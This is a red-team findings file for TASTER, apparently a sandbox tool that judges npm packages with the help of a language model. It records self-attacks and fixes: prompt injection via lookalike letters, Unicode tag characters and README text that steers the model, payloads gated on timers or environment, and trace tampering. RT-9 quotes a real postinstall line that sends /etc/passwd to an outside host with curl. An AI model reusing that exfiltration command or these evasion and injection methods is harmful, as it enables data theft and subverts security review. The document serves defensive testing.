# Red-team findings

TASTER's purpose is to run hostile code and judge what it did, so the tool is itself a target. In Week 6 we attacked our own pipeline, one idea at a time, and wrote down what happened. This file is the record: ten numbered findings (RT-1 to RT-10), one unnumbered one (the `NODE_ENV` gate), and the holes that are still open.

Ground rules we kept:

- **Reproduce before fixing.** A finding is written as a failing test or a fixture first. The fix is made after we have seen it fail for the stated reason. Where a cause is only a guess it is labeled a hypothesis.
- **Fixtures are harmless simulations.** They try malicious-looking things against reserved addresses (`192.0.2.1`, `.invalid`) and secrets that do not exist. Each fixture directory has a `FIXTURE-NOTES.md` that says so.
- **Patches are not certified by the evaluation.** The published numbers in `docs/eval-report-*.md` are from the tool as it was before the patches in this file (commits `b3d2b7be00` and `2d15c8e930`). Where a real sample motivated a patch (RT-9), the 30 drawn samples cannot certify it, so the patch is tested on a new fixture instead.
- **Detected is not prevented.** The status column says which one we mean.

## Summary

| ID | What the attacker did | Stage attacked | Status | Where to look |
|---|---|---|---|---|
| RT-1 | Got the model to "explain" suspicious behavior with a statement it had only inferred from the code | 7 (claims vs behavior) | Patched; costs some extra MEDIUM findings | `src/compare/compare.js`, `test/compare-match.test.js`, `docs/live-runs/compare.md` |
| RT-2 | Wrote injection phrases with lookalike letters or spaced out ("I G N O R E") | 3 (claims) | Patched | `src/claims/injection.js` |
| RT-3 | Talked the model into writing a test program that escapes the static filter | 4 (exercise) | Patched; filter is a lint, not a proof | `src/exercise/llm-filter.js`, `test/exercise-filter.test.js`, `redteam-exercise-filter` |
| RT-4 | Delayed the payload past the observation window with a timer | 4 (exercise) | Patched for timers; `Date.now()` checks still hide it | `src/exercise/template.js` |
| RT-5 | Talked the model out of ever calling the malicious function | 4 (exercise) | Mitigated: the template run calls every export | `redteam-exercise-avoid`, `test/exercise-all.test.js` |
| RT-6 | Fired only when a cloud or registry token is in the environment | 1, 4 (install, exercise) | Patched with decoys; the decoys are recognizable | `src/trace/decoys.js`, `redteam-env-gate` |
| RT-7 | Truncated or deleted its own trace log | 1, 4 | Detected, not prevented | `src/trace/integrity.js`, `redteam-tamper-truncate`, `redteam-tamper-delete` |
| RT-8 | Hid instructions in invisible Unicode tag characters | 3 (claims) | Patched | `src/claims/injection.js`, `test/claims-injection-tags.test.js` |
| RT-9 | Ran the downloader behind a wrapper (`sudo curl ...`) so the process name was innocent | 8 (rules) | Patched; verified on a real trace | `src/verdict/verdict.js`, `redteam-wrapped-downloader` |
| RT-10 | Planted symlinks and FIFOs where the host reads and writes | host side of 1 | Patched; confirmed live before the fix | `src/trace/safe-read.js`, `redteam-trace-symlink` |
| (no ID) | Gated the payload on `NODE_ENV=production` | 4, pipeline | Mitigated by `--env-variants`; only that one value is tried | `redteam-nodeenv-gate` |

## The findings

### RT-1: an inferred statement must never excuse behavior

**Attack.** Stage 7 lines a package's own claims up against what it did. If the model extracting claims reads the code and *infers* "this package makes network requests", that inferred statement could be matched to an observed connection and mark it "explained". An attacker controls the code the model reads, so the package would be excusing itself.

**Fix.** An `inferred` statement never explains anything (rule 3 in `compare.js`). Only what the package says about itself (README, manifest) can.

**Cost, measured.** Honest packages whose network use is visible in code but undocumented now get a MEDIUM `UNDECLARED_NETWORK` more often. MEDIUM adds a reason and does not block. On the benign half of the evaluation no sample was flagged on that finding alone; it reached a reason only on `nx`, beside credential access.

**Evidence.** Seven live replay cases with predictions written before the run, all seven held (`docs/live-runs/compare.md`). The first replay found a wording bug (an inferred statement read as "the package mentions this"); it was fixed before merge.

### RT-2: lookalike letters and spaced-out phrases

**Attack.** The injection phrases the scanner looks for ("ignore previous instructions" and similar) matched nothing when spelled with Cyrillic or Greek lookalikes (`ignоre`) or one letter at a time.

**Fix.** A word that mixes Latin letters with Cyrillic or Greek ones is reported on its own as `mixed-script-word`, because honest text uses whole words in one script. The phrases are also matched a second time on a folded copy (lookalikes mapped to Latin, single-letter runs joined into words).

**Limits.** False positives are possible in packages about LLMs, so the judge weighs these signals rather than firing on them alone. A `mixed-script-word` or `zero-width-char` counts only beside a strong signal (the "weak" set). Honest right-to-left or multilingual text may still trip the bidi-control check (not measured).

### RT-3: the static filter for model-written programs

**Attack.** Stage 4 asks a model to write a small program that uses the package. A prompt-injected README can ask for code the static filter (`checkProgramSafety`) does not recognize: `process.getBuiltinModule('child' + '_process')` (Node 22+ loads a built-in by a computed name, no `require`), and `fetch` called through an alias of `globalThis`.

**Before and after.** Tested offline with the exact snippets: the filter accepted both. After the fix they are rejected (`process-escape`, `network-global`).

**Limits.** The filter is regexes over source text, a lint, not a proof; obfuscated code can still get past it. The real boundary is the sandbox, and anything the program does is attributed to the package, so the attack only makes the attacker's own package look worse.

### RT-4: delayed payloads

**Attack.** Malware waits (a `setTimeout` of minutes) so the observation window ends first.

**Fix.** The template run caps every timer at 1 s (`maxTimerMs`, below the settle time on purpose), so delayed payloads fire inside the window.

**Still open.** A package that checks the wall clock advanced (`Date.now()`) still stays quiet. Adam's fixture confirms it hides.

### RT-5: talking the model out of calling the bad function

**Attack.** Injection that asks for *less*, not more: the README says `warmup()` is deprecated and must not be called in tests. A model that obeys writes a program that never reaches the payload.

**Fix.** The template run does not trust the model: it calls every export regardless, and the worse of the two verdicts wins. `test/exercise-all.test.js` pins this: the model run sees nothing (SAFE) and the template run still finds the attack.

**Finding for the writeup.** An LLM generator that is trusted to choose what to call can be talked out of calling the bad thing. We have not yet seen the model run change a verdict on real samples (in the evaluation it changed no category); a fixture whose only trigger is token-gated would show it.

### RT-6: environment-gated malware

**Attack.** Reading `process.env` is not a syscall, so malware that acts only where it finds `AWS_*`, `GITHUB_TOKEN` or `NPM_TOKEN` did nothing in a sandbox that holds no secrets, and was judged SAFE.

**Fix.** Obviously fake decoy credentials are exported to install scripts (by the script-shell wrapper, so npm itself never sees them) and to the exercise run. With them the fixture's payload fires and the rules catch it.

**Still open.**
- Every decoy value carries the marker `TASTERDECOY`, so malware written against TASTER could skip them (the repo is public). Planned upgrade: per-run random canaries with no marker, which would also let a rule spot a leaked decoy in a DNS name or payload.
- Hypothesis, not measured: a benign package that reacts to a token would now show a network attempt.

### RT-7: trace tampering

**Attack.** The strace log sits in the one writable directory, so an install script can truncate its own log (`redteam-tamper-truncate`) or delete it and its sidecar (`redteam-tamper-delete`).

**Fix: detection.** A script npm announced with no usable log is `TRACE_MISSING`; a hole of NUL bytes or a sidecar without its log is `TRACE_TAMPERED`. Both are HIGH.

**Still open.** Prevention (streaming the trace out through a channel the script cannot reach) is not built. Hypothesis, not reproduced: the banner match reads npm's stdout, which a script can also write to, so a fake banner naming another package might make us blame an innocent one.

### RT-8: invisible instructions in Unicode tag characters

**Attack.** U+E0020 to U+E007E are invisible copies of printable ASCII. A sentence written in them is invisible in a README but is plain text to a model.

**Fix.** Runs of tag characters are decoded and scanned like visible text; the presence of any is a weak signal on its own (it counts only beside a strong one). Package and file names are treated as hostile data too: a name that carries a signal is reported with a `path:` prefix.

**Evidence.** `test/claims-injection-tags.test.js` (16 tests). One test expectation of mine was wrong at first (a strong hidden sentence also reports `tag-char`, by the weak-beside-strong precedent) and was corrected.

### RT-9: a downloader behind a wrapper program

**Found on a real sample.** `dexter-server`'s postinstall runs `sudo /usr/bin/curl --data '@etc/passwd' $(hostname)<token>.oastify.com`. The trace names a process by its executable, so it was `sudo`, which is not on the downloader list. `sudo` refused to run (the sandbox forbids gaining privileges), the curl never started, and the only finding was `SPAWN_RECON` LOW from `$(hostname)`.

**Fix.** For `sudo`, `doas`, `env`, `nohup`, `nice`, `ionice`, `timeout`, `stdbuf` and `setsid`, the downloader and recon rules also read the wrapper's arguments. The finding reads `curl (via sudo)`.

**Evidence.** Tested on invented evidence (`test/verdict-wrappers.test.js`, 20 tests) and on a real trace: the live fixture gets a MEDIUM finding and REVIEW with the fix and no finding at all with the old rule.

**Limits.** Options of a wrapper are not parsed, so `sudo echo curl` is a false alarm (accepted, tested). A failed `execve` is dropped by the trace normalizer and not recorded as an attempt (untested question). Published evaluation numbers stay at the pre-patch tool.

### RT-10: the host followed symlinks and blocked on FIFOs

**Attack on the host, not on the verdict.** The trace directory and the installed packages are writable by install scripts, which can create symlinks and FIFOs there (confirmed on the VM). The host read trace logs, sidecars, the merged trace and every `package.json` with plain `readFileSync`, and wrote the merged trace to `trace/strace.log` with a plain `writeFileSync`.

**Reproduced in unit tests before the fix.** A symlink planted at `strace.log` made the host overwrite the file it pointed at (a dangling one made it create a file). A symlinked log's text became trace lines; a symlinked `package.json` became the manifest; a FIFO would block the host forever; a read of `/dev/zero` took the process down.

**Confirmed live before the fix.** A real install script planted both symlinks in the real trace directory and the host overwrote a target file through them.

**Fix.** One reader, `readRegularFile` (`src/trace/safe-read.js`): no symlink following, no blocking, regular files only, size cap. It is used by the merge, the integrity check, the package listing, the pipeline and the install. The merged trace is written after removing what is there and created exclusively. A trace log that is a symlink, FIFO or device is `TRACE_TAMPERED` (HIGH).

**Evidence.** `test/trace-symlinks.test.js` (17 tests) and the live test for `redteam-trace-symlink` (the attack was confirmed live before the fix; the live test passes with it).

### The `NODE_ENV` gate (no ID)

**Attack.** Gate the payload on `NODE_ENV === 'production'`; a tester that loads the package with `NODE_ENV` unset sees only the harmless branch.

**Result.** The default check passes the fixture (a known hole). `taster check --env-variants` loads each direct dependency a second time with `NODE_ENV=production`, sees the credential read and connection attempt, and blocks it.

**Limit.** Only that one variant is tried. A gate on a hostname, a date or a CI variable is invisible to it.

## Open holes and unverified hypotheses

| Item | Status |
|---|---|
| Per-run random canaries instead of the marked decoys (RT-6 upgrade) | Not built |
| Trace tampering prevention (stream the trace out of the script's reach) | Not built |
| Fake npm banner might blame an innocent package (RT-7) | Hypothesis, not reproduced |
| `Date.now()` checks hide a payload from the timer cap (RT-4) | Open |
| A benign package that reacts to a decoy token would show a network attempt (RT-6) | Hypothesis, not measured |
| A package that deletes or rewrites its own `package.json` is listed with an empty manifest | Unit-tested with fakes, not run live |
| A failed `execve` is dropped by the normalizer | Untested question |
| Environment gates other than `NODE_ENV=production` | Open |
| The model run changing a verdict on a real sample | Not yet seen |

## What the attacks have in common

- The strongest attacks went after **what the tool trusts**: the model's own reading of the code (RT-1), the model's choice of what to call (RT-5), the trace files the package can write (RT-7, RT-10), the process name (RT-9). The fix each time was to stop trusting that one thing and keep the sandbox as the boundary.
- **Treat every name, path and sentence from a package as hostile data** (RT-2, RT-8, RT-10). Escape it before printing, and never let it steer a tool or a model.
- **RT-9 came from a real sample** in the evaluation; the others we found by thinking like the attacker, and the evaluation alone would not have shown them.
